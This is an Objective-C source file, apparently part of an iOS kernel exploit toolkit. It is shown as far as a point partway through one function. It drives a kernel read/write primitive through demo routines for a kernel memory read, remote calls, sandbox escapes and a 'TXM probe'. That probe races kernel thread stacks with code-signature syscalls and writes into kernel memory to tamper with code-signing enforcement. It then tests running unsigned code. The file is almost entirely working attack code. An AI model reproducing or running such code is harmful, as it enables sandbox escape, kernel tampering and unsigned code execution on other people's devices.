#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <mach-o/dyld.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <setjmp.h>
#import <signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <dlfcn.h>

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);
extern int syscall(int number, ...);
extern void sys_icache_invalidate(void *addr, size_t size);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

#define P1M_NMODES 6

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;
static uint64_t P1mRd64(const uint8_t* p) { uint64_t v = 0; memcpy(&v, p, 8); return v; }
static uint32_t P1mRd32(const uint8_t* p) { uint32_t v = 0; memcpy(&v, p, 4); return v; }
static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}
static uint64_t TXMP1Read64(uint64_t addr) { uint64_t v = 0; TXMP1Read(addr, &v, 8); return v; }

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gECycles = 0;
static volatile int gP1mMode = 0;
static volatile uint64_t gP1mOps[P1M_NMODES];
static volatile uint64_t gP1mOK[P1M_NMODES];
static volatile uint32_t gP1mErr[P1M_NMODES];

typedef struct {
    int64_t fs_file_start;
    uint64_t fs_blob_start;
    uint64_t fs_blob_size;
    uint64_t fs_fsignatures_size;
    char fs_cdhash[20];
    int fs_hash_type;
} P1mFSigs;

typedef kern_return_t (*P1mRemapFn)(vm_map_t, uint64_t*, uint64_t, uint64_t, int, vm_map_t, uint64_t, boolean_t, vm_prot_t*, vm_prot_t*, vm_inherit_t);
typedef kern_return_t (*P1mProtFn)(vm_map_t, uint64_t, uint64_t, boolean_t, vm_prot_t);
typedef kern_return_t (*P1mDeallocFn)(vm_map_t, uint64_t, uint64_t);

static uint8_t* gSigBuf = NULL;
static uint64_t gSigSize = 0, gSigFileOff = 0;
static uint8_t* gDylibSigBuf = NULL;
static uint64_t gDylibSigSize = 0;
static uint8_t* gMainBinBuf = NULL;
static uint64_t gMainFsize = 0;
static int gMainFd = -1;
static char gExePathC[1024] = {0};
static char gTmpDirC[1024] = {0};

static uint32_t P1mCdExecFlags(const uint8_t* blob, uint64_t bsz) {
    if (bsz < 12) return 0xffffffffu;
    uint32_t cnt = __builtin_bswap32(*(const uint32_t*)(blob + 8));
    for (uint32_t i = 0; i < cnt && i < 16; i++) {
        const uint8_t* ent = blob + 12 + i * 8;
        if ((const uint8_t*)(ent + 8) > blob + bsz) break;
        uint32_t st = __builtin_bswap32(*(const uint32_t*)ent);
        uint32_t so = __builtin_bswap32(*(const uint32_t*)(ent + 4));
        if (so + 0x54 > bsz) continue;
        if (st == 0 || (st >= 0x1000 && st <= 0x1004)) {
            const uint8_t* cd = blob + so;
            uint32_t ver = __builtin_bswap32(*(const uint32_t*)(cd + 8));
            if (ver >= 0x20400) return __builtin_bswap32(*(const uint32_t*)(cd + 0x50));
        }
    }
    return 0xffffffffu;
}

static BOOL P1mExtractSig(const char* path, uint8_t** outB, uint64_t* outS, uint64_t* outOff, uint32_t* outExecFlags, uint32_t* outFiletype) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return NO;
    uint8_t hdr[16384];
    ssize_t n = read(fd, hdr, sizeof(hdr));
    if (n < 64) { close(fd); return NO; }
    if (P1mRd32(hdr) != 0xfeedfacf) { close(fd); return NO; }
    uint32_t ncmds = P1mRd32(hdr + 16), sizeofcmds = P1mRd32(hdr + 20);
    if (outFiletype) *outFiletype = P1mRd32(hdr + 12);
    if (32 + sizeofcmds > sizeof(hdr) || ncmds > 1024) { close(fd); return NO; }
    uint32_t off = 32, doff = 0, dsz = 0;
    for (uint32_t i = 0; i < ncmds && off + 16 <= 32 + sizeofcmds; i++) {
        uint32_t cmd = P1mRd32(hdr + off), csz = P1mRd32(hdr + off + 4);
        if (csz < 8) break;
        if (cmd == 0x1d && csz >= 16) { doff = P1mRd32(hdr + off + 8); dsz = P1mRd32(hdr + off + 12); break; }
        off += csz;
    }
    if (!doff || dsz < 0x100 || dsz > 0x500000) { close(fd); return NO; }
    uint8_t* b = (uint8_t*)malloc(dsz);
    if (!b) { close(fd); return NO; }
    if (pread(fd, b, dsz, (off_t)doff) != (ssize_t)dsz) { free(b); close(fd); return NO; }
    close(fd);
    *outB = b; *outS = dsz; if (outOff) *outOff = doff;
    if (outExecFlags) *outExecFlags = P1mCdExecFlags(b, dsz);
    return YES;
}

static int P1mMakeMachoTmpFd(int* genCounter) {
    char p[1200];
    int gen = (*genCounter)++;
    snprintf(p, sizeof(p), "%sp1m_cp_%u_%d.macho", gTmpDirC, (unsigned int)getpid(), gen);
    int fd = open(p, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return -1;
    unlink(p);
    if (!gMainBinBuf || gMainFsize == 0 || write(fd, gMainBinBuf, (size_t)gMainFsize) != (ssize_t)gMainFsize) {
        close(fd); return -1;
    }
    return fd;
}

static void* P1mWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    @autoreleasepool {
        NSString* td = NSTemporaryDirectory();
        if (td) strlcpy(gTmpDirC, [td UTF8String], sizeof(gTmpDirC));
        NSString* ep = [[NSBundle mainBundle] executablePath];
        if (ep) strlcpy(gExePathC, [ep UTF8String], sizeof(gExePathC));
        NSString* bp = [[NSBundle mainBundle] bundlePath];
        uint32_t mainFt = 0, mainExFl = 0;
        if (ep) {
            P1mExtractSig([ep UTF8String], &gSigBuf, &gSigSize, &gSigFileOff, &mainExFl, &mainFt);
            int fd = open([ep UTF8String], O_RDONLY);
            if (fd >= 0) {
                struct stat st;
                if (fstat(fd, &st) == 0 && st.st_size > 0x1000) {
                    gMainFsize = (uint64_t)st.st_size;
                    gMainBinBuf = (uint8_t*)malloc(gMainFsize);
                    size_t done = 0;
                    while (gMainBinBuf && done < gMainFsize) {
                        ssize_t r = read(fd, gMainBinBuf + done, gMainFsize - done);
                        if (r <= 0) break;
                        done += (size_t)r;
                    }
                }
                close(fd);
            }
        }
        uint32_t dyExFl = 0xffffffffu, dyFt = 0; NSString* dyPath = nil;
        if (bp) {
            NSFileManager* fm = [NSFileManager defaultManager];
            NSDirectoryEnumerator* en = [fm enumeratorAtPath:bp];
            NSString* rel;
            while ((rel = [en nextObject]) != nil) {
                if (ep && [[bp stringByAppendingPathComponent:rel] isEqualToString:ep]) continue;
                NSString* full = [bp stringByAppendingPathComponent:rel];
                uint8_t* b = NULL; uint64_t s = 0, o = 0; uint32_t exf = 0xffffffffu, ft = 0;
                if (P1mExtractSig([full UTF8String], &b, &s, &o, &exf, &ft) && ft != 2) {
                    if (!gDylibSigBuf) { gDylibSigBuf = b; gDylibSigSize = s; dyExFl = exf; dyFt = ft; dyPath = full; }
                    else free(b);
                } else if (b) free(b);
            }
        }
        TXMP1_LOG(@"P1m sig info: mainFt=%u mainExecFlags=%#x mainSig=%llu dyFt=%u dyExecFlags=%#x dySig=%llu dyPath=%@ mainFsize=%llu",
                  mainFt, mainExFl, (unsigned long long)gSigSize, dyFt, dyExFl, (unsigned long long)gDylibSigSize, dyPath ?: @"NONE", (unsigned long long)gMainFsize);
    }
    gMainFd = open(gExePathC, O_RDONLY);
    void* execSrc = gMainFd >= 0 ? mmap(NULL, 0x10000, PROT_READ | PROT_EXEC, MAP_PRIVATE, gMainFd, 0) : MAP_FAILED;
    if (execSrc == MAP_FAILED) execSrc = NULL;

    P1mRemapFn fnRemap = (P1mRemapFn)dlsym(RTLD_DEFAULT, "mach_vm_remap");
    P1mProtFn fnProt = (P1mProtFn)dlsym(RTLD_DEFAULT, "mach_vm_protect");
    P1mDeallocFn fnDealloc = (P1mDeallocFn)dlsym(RTLD_DEFAULT, "mach_vm_deallocate");
    uint32_t selfTaskPort = (uint32_t)mach_task_self();

    uint64_t ringDst[2048]; memset(ringDst, 0, sizeof(ringDst));
    int ringN = 0, ringIdx = 0;
    int realGen = 0;
    int curTmpFd = P1mMakeMachoTmpFd(&realGen);

    TXMP1_LOG(@"P1m worker ready execSrc=%p mainFd=%d tmpFd=%d fnRemap=%p fnProt=%p fnDealloc=%p",
              execSrc, gMainFd, curTmpFd, (void*)fnRemap, (void*)fnProt, (void*)fnDealloc);

    gEStage = 1;
    int lastMode = -1;
    uint64_t localOps = 0, localOK = 0;
    uint32_t lastErr = 0;
    uint64_t rot = 0, keyOff = 0;

    while (!gEStop) {
        int m = gP1mMode;
        if (m < 0 || m >= P1M_NMODES) m = 0;
        if (m != lastMode) {
            if (lastMode >= 0) {
                gP1mOps[lastMode] = localOps; gP1mOK[lastMode] = localOK; gP1mErr[lastMode] = lastErr;
            }
            localOps = 0; localOK = 0; lastErr = 0; lastMode = m;
        }
        long ret = -1; uint32_t err = 0;
        if (m <= 2) {
            if ((rot % 64) == 63 || curTmpFd < 0) {
                if (curTmpFd >= 0) close(curTmpFd);
                curTmpFd = P1mMakeMachoTmpFd(&realGen);
            }
            uint64_t maxPages = gMainFsize > 0x4000 ? ((gMainFsize - 0x2000) >> 14) : 1;
            uint64_t pageOff = ((keyOff++) % (maxPages ? maxPages : 1)) * 0x4000ULL;
            P1mFSigs fs; memset(&fs, 0, sizeof(fs));
            fs.fs_file_start = (int64_t)pageOff;
            if (m == 0) {
                uint8_t* b = gDylibSigBuf ? gDylibSigBuf : gSigBuf;
                uint64_t bs = gDylibSigBuf ? gDylibSigSize : gSigSize;
                fs.fs_blob_start = (uint64_t)b; fs.fs_blob_size = bs;
                if (b && curTmpFd >= 0) ret = syscall(406, curTmpFd, 59, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
            } else if (m == 1) {
                fs.fs_blob_start = (uint64_t)gSigBuf; fs.fs_blob_size = gSigSize;
                if (gSigBuf && curTmpFd >= 0) ret = syscall(406, curTmpFd, 59, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
            } else {
                fs.fs_blob_start = gSigFileOff - (uint64_t)pageOff; fs.fs_blob_size = gSigSize;
                if (gSigBuf && curTmpFd >= 0) ret = syscall(406, curTmpFd, 61, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
            }
        } else if (m == 3) {
            if (fnRemap && fnProt && fnDealloc && execSrc) {
                uint64_t dst = 0; vm_prot_t cp = 0, mp = 0;
                uint64_t src = (uint64_t)execSrc + ((rot & 3) * 0x4000ULL);
                kern_return_t kr = fnRemap(selfTaskPort, &dst, 0x4000, 0, 1, selfTaskPort, src, (boolean_t)(rot & 1), &cp, &mp, 2);
                if (kr == KERN_SUCCESS) {
                    vm_prot_t prot = (rot & 2) ? 5 : 7;
                    kern_return_t kr2 = fnProt(selfTaskPort, dst, 0x4000, 0, prot);
                    volatile uint8_t t = *(volatile uint8_t*)dst; (void)t;
                    fnDealloc(selfTaskPort, dst, 0x4000);
                    ret = 0; err = (uint32_t)kr2;
                } else { ret = -1; err = (uint32_t)kr; }
            }
        } else if (m == 4) {
            if (fnRemap && fnProt && fnDealloc && execSrc) {
                uint64_t dst = 0; vm_prot_t cp = 0, mp = 0;
                kern_return_t kr = fnRemap(selfTaskPort, &dst, 0x4000, 0, 1, selfTaskPort, (uint64_t)execSrc, 1, &cp, &mp, 2);
                if (kr == KERN_SUCCESS) {
                    fnProt(selfTaskPort, dst, 0x4000, 0, (rot & 2) ? 5 : 7);
                    volatile uint8_t t = *(volatile uint8_t*)dst; (void)t;
                    if (ringN == 2048 && ringDst[ringIdx]) fnDealloc(selfTaskPort, ringDst[ringIdx], 0x4000);
                    ringDst[ringIdx] = dst;
                    ringIdx = (ringIdx + 1) % 2048;
                    if (ringN < 2048) ringN++;
                    ret = 0; err = 0;
                } else { ret = -1; err = (uint32_t)kr; }
            }
        } else {
            if (gMainFd >= 0 && gMainFsize > 0x10000) {
                uint64_t maxOff = (gMainFsize - 0x8000) & ~0x3fffULL;
                if (maxOff < 0x4000) maxOff = 0x4000;
                uint64_t off = ((rot & 0x3fULL) * 0x4000ULL) % maxOff;
                void* p = mmap(NULL, 0x8000, PROT_READ | PROT_EXEC, MAP_PRIVATE, gMainFd, (off_t)off);
                if (p != MAP_FAILED) {
                    volatile uint8_t a = *(volatile uint8_t*)p;
                    volatile uint8_t b = *(volatile uint8_t*)((uint8_t*)p + 0x4000);
                    (void)a; (void)b;
                    munmap(p, 0x8000);
                    ret = 0; err = 0;
                } else { ret = -1; err = errno; }
            }
        }
        localOps++;
        if (ret == 0) localOK++;
        lastErr = err;
        rot++;
        if ((localOps & 0xf) == 0) {
            gP1mOps[m] = localOps; gP1mOK[m] = localOK; gP1mErr[m] = lastErr;
            gECycles++;
        }
    }
    if (fnDealloc) {
        for (int i = 0; i < 2048; i++) if (ringDst[i]) fnDealloc(selfTaskPort, ringDst[i], 0x4000);
    }
    if (curTmpFd >= 0) close(curTmpFd);
    gP1mOps[lastMode >= 0 ? lastMode : 0] = localOps;
    gP1mOK[lastMode >= 0 ? lastMode : 0] = localOK;
    gP1mErr[lastMode >= 0 ? lastMode : 0] = lastErr;
    return NULL;
}

typedef struct {
    uint64_t pPtr, csPtr, o;
    uint32_t pOff, csOff, sel, origQ0Hi, na, nout;
    int isCatA;
} P1mCand;

static sigjmp_buf gP1mJmp;
static void P1mSigHandler(int sig) { siglongjmp(gP1mJmp, sig); }

static void P1mPostDeinitExecTest(void) {
    struct sigaction sa; memset(&sa, 0, sizeof(sa)); sa.sa_handler = P1mSigHandler;
    sigaction(SIGSEGV, &sa, NULL); sigaction(SIGBUS, &sa, NULL); sigaction(SIGILL, &sa, NULL);
    int jv = sigsetjmp(gP1mJmp, 1);
    if (jv != 0) { TXMP1_LOG(@"POSTEXEC signal caught sig=%d", jv); return; }
    void* p = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    if (p == MAP_FAILED) { TXMP1_LOG(@"POSTEXEC anon RW mmap failed errno=%d", errno); return; }
    uint32_t code[2] = {0xd2800540u, 0xd65f03c0u}; // mov x0, #42; ret
    memcpy(p, code, 8);
    sys_icache_invalidate(p, 8);
    int mr = mprotect(p, 0x4000, PROT_READ | PROT_EXEC);
    int me = errno;
    uint32_t csf = 0; csops(getpid(), 0, &csf, 4);
    TXMP1_LOG(@"POSTEXEC after-deinit mprotect RX ret=%d errno=%d csops=%#x", mr, me, csf);
    if (mr == 0) {
        int r = ((int(*)(void))p)();
        TXMP1_LOG(@"POSTEXEC CALLED UNSIGNED CODE ret=%d (expect 42)", r);
    }
    void* rwx = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANON, -1, 0);
    int re = errno;
    TXMP1_LOG(@"POSTEXEC RWX mmap=%p errno=%d", rwx, re);
    if (rwx != MAP_FAILED) {
        memcpy(rwx, code, 8); sys_icache_invalidate(rwx, 8);
        int r2 = ((int(*)(void))rwx)();
        TXMP1_LOG(@"POSTEXEC CALLED RWX ret=%d (expect 42)", r2);
    }
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1m (fcntl codesig carriers + signed mmap/remap scan + tightly-gated wrapper-frame sel41 race)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly: %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint16_t asType24 = 0xffff;
      TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0;
      TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS=%#llx type24=%u allow0=%u csflags=%#x pmap=%#llx map=%#llx", (unsigned long long)txmAS, asType24, allow0, csflags0, (unsigned long long)pmap, (unsigned long long)map);

      gEStage = 0; gEStop = 0; gEPort = 0; gECycles = 0; gP1mMode = 0;
      for (int i = 0; i < P1M_NMODES; i++) { gP1mOps[i] = 0; gP1mOK[i] = 0; gP1mErr[i] = 0; }
      pthread_t wth;
      pthread_create(&wth, NULL, P1mWorker, NULL);
      for (int i = 0; i < 4000 && gEStage != 1; i++) usleep(1000);
      for (int i = 0; i < 2000 && gEPort == 0; i++) usleep(1000);
      __sync_synchronize();

      uint64_t wThreadPort = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      uint64_t ksBase = 0;
      if (rok && wThreadPort >= gKmapMin && wThreadPort < gKmapMax) {
          uint64_t ksRaw = TXMP1Read64(wThreadPort + 0xf0);
          uint64_t ssRaw = TXMP1Read64(wThreadPort + 0x150);
          uint64_t ssCanon = RCDemoPointerForAccess(ssRaw);
          if ((ksRaw & 0x3fffULL) == 0 && ksRaw >= gKmapMin && ksRaw + 0x4000 <= gKmapMax && ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000) {
              ksBase = ksRaw;
          }
      }
      TXMP1_LOG(@"wThreadPort=%#llx ksBase=%#llx verified=%d", (unsigned long long)wThreadPort, (unsigned long long)ksBase, ksBase != 0);

      uint8_t* buf = (uint8_t*)malloc(0x4000);
      uint8_t allowAfter = allow0;
      double modeTargetRate[P1M_NMODES]; for (int i = 0; i < P1M_NMODES; i++) modeTargetRate[i] = 0;
      const uint64_t modQ0 = 0x0100000000000029ULL; // sel=41, failure_fatal=0, failure_silent=1

      if (ksBase && asType24 != 1) {
          // Phase 1: empirical scan of 6 carrier modes (2.0s each = ~12s)
          for (int m = 0; m < P1M_NMODES; m++) {
              gP1mMode = m; __sync_synchronize();
              usleep(20000);
              uint64_t ops0 = gP1mOps[m], ok0 = gP1mOK[m];
              uint32_t sh[64] = {0}, n0h[64] = {0};
              uint64_t strict = 0, catA = 0, catB = 0, n0tot = 0;
              int snaps = 0;
              struct timespec s0, sn;
              clock_gettime(CLOCK_MONOTONIC, &s0);
              while (1) {
                  clock_gettime(CLOCK_MONOTONIC, &sn);
                  double el = (double)(sn.tv_sec - s0.tv_sec) + (double)(sn.tv_nsec - s0.tv_nsec) / 1e9;
                  if (el >= 2.0) break;
                  snaps++;
                  if (krw_kreadbuf(ksBase, buf, 0x4000) != KRWStatusOK) continue;
                  for (uint32_t o = 0x40; o <= 0x3e00; o += 8) {
                      uint64_t csPtr = P1mRd64(buf + o + 8);
                      if (csPtr != ksBase + o + 0xd8) continue;
                      uint64_t pPtr = P1mRd64(buf + o);
                      if ((pPtr & 7) || pPtr < csPtr || (pPtr - csPtr) > 0x50 || ((pPtr - csPtr) & 0xf)) continue;
                      uint32_t pOff = (uint32_t)(pPtr - ksBase);
                      uint32_t csOff = (uint32_t)(csPtr - ksBase);
                      if (pOff + 0x20 > 0x4000 || csOff + 8 > 0x4000 || pOff < 0x100) continue;
                      uint32_t sel = P1mRd32(buf + pOff);
                      uint32_t na = P1mRd32(buf + pOff + 0xc);
                      uint32_t nout = P1mRd32(buf + pOff + 0x10);
                      if (sel < 1 || sel > 56 || na > 7 || nout > 8) continue;
                      uint64_t regs0 = P1mRd64(buf + o + 0x18);
                      if (regs0 < 0x1000000ULL || regs0 >= 0xffffff0000000000ULL) continue;
                      strict++; sh[sel]++;
                      uint64_t c0 = P1mRd64(buf + csOff);
                      if (nout == 0 && na >= 1 && na <= 5 && sel != 41) {
                          if (c0 == txmAS) { catA++; }
                          else { n0tot++; n0h[sel]++; if (sel == 21 || sel == 24) catB++; }
                      }
                  }
              }
              double secs = 2.0;
              double opsRate = (double)(gP1mOps[m] - ops0) / secs;
              uint64_t okOps = gP1mOK[m] - ok0;
              modeTargetRate[m] = (double)(catA + catB) / secs;
              NSString* hs = @"", *nh = @"";
              for (int s = 1; s <= 56; s++) {
                  if (sh[s]) hs = [hs stringByAppendingFormat:@"%u:%u ", s, sh[s]];
                  if (n0h[s]) nh = [nh stringByAppendingFormat:@"%u:%u ", s, n0h[s]];
              }
              TXMP1_LOG(@"SCAN m=%d snaps=%d ops/s=%.0f okFrac=%.3f strict/s=%.0f catA/s=%.0f catB/s=%.0f n0tot=%llu lastErr=%u hist={%@} n0hist={%@}",
                        m, snaps, opsRate, opsRate > 0 ? (double)okOps / (opsRate * secs) : 0.0,
                        (double)strict / secs, (double)catA / secs, (double)catB / secs, (unsigned long long)n0tot,
                        gP1mErr[m], hs, nh);
          }

          // Phase 2: race on best modes (interleave top 2 if close, else best)
          int bestM = 0;
          for (int m = 1; m < P1M_NMODES; m++) if (modeTargetRate[m] > modeTargetRate[bestM]) bestM = m;
          int bestSum = 0; for (int m = 0; m < P1M_NMODES; m++) bestSum += (int)modeTargetRate[m];
          TXMP1_LOG(@"RACE START bestMode=%d bestRate=%.0f sumRates=%d", bestM, modeTargetRate[bestM], bestSum);

          uint64_t wOK = 0, landed = 0, strictSeen = 0, catAseen = 0, catBseen = 0;
          BOOL hit = NO;
          struct timespec tsStart, tsNow, tsLog;
          clock_gettime(CLOCK_MONOTONIC, &tsStart);
          tsLog = tsStart;
          int snapCount = 0;
          gP1mMode = bestM; __sync_synchronize();

          while (!hit) {
              snapCount++;
              if (krw_kreadbuf(ksBase, buf, 0x4000) == KRWStatusOK) {
                  P1mCand cands[16];
                  int nc = 0;
                  for (uint32_t o = 0x40; o <= 0x3e00 && nc < 16; o += 8) {
                      uint64_t csPtr = P1mRd64(buf + o + 8);
                      if (csPtr != ksBase + o + 0xd8) continue;
                      uint64_t pPtr = P1mRd64(buf + o);
                      if ((pPtr & 7) || pPtr < csPtr || (pPtr - csPtr) > 0x50 || ((pPtr - csPtr) & 0xf)) continue;
                      uint32_t pOff = (uint32_t)(pPtr - ksBase);
                      uint32_t csOff = (uint32_t)(csPtr - ksBase);
                      if (pOff + 0x20 > 0x4000 || csOff + 8 > 0x4000 || pOff < 0x100) continue;
                      uint32_t sel = P1mRd32(buf + pOff);
                      uint32_t na = P1mRd32(buf + pOff + 0xc);
                      uint32_t nout = P1mRd32(buf + pOff + 0x10);
                      if (sel < 1 || sel > 56 || sel == 41 || sel == 2 || nout != 0 || na < 1 || na > 5) continue;
                      uint64_t regs0 = P1mRd64(buf + o + 0x18);
                      if (regs0 < 0x1000000ULL || regs0 >= 0xffffff0000000000ULL) continue;
                      uint64_t c0 = P1mRd64(buf + csOff);
                      BOOL isA = (c0 == txmAS);
                      BOOL isB = (!isA && (sel == 21 || sel == 24));
                      strictSeen++;
                      if (!isA && !isB) continue;
                      if (isA) catAseen++; else catBseen++;
                      cands[nc].pPtr = pPtr; cands[nc].csPtr = csPtr; cands[nc].o = o;
                      cands[nc].pOff = pOff; cands[nc].csOff = csOff; cands[nc].sel = sel;
                      cands[nc].na = na; cands[nc].nout = nout; cands[nc].isCatA = isA ? 1 : 0;
                      nc++;
                  }
                  for (int ci = 0; ci < nc && !hit; ci++) {
                      uint64_t pA = cands[ci].pPtr;
                      uint64_t cA = cands[ci].csPtr;
                      uint32_t oSel = cands[ci].sel;
                      int maxR = cands[ci].isCatA ? 32 : 24;
                      for (int r = 0; r < maxR; r++) {
                          if (!cands[ci].isCatA) {
                              // Category B: ensure cs[0] == txmAS first, verify p still un-read original selector, then arm p
                              if (krw_kwrite64_exact_noreadback(cA, txmAS) != KRWStatusOK) break;
                              wOK++;
                              uint64_t preQ = 0;
                              if (!TXMP1Read(pA, &preQ, 8)) break;
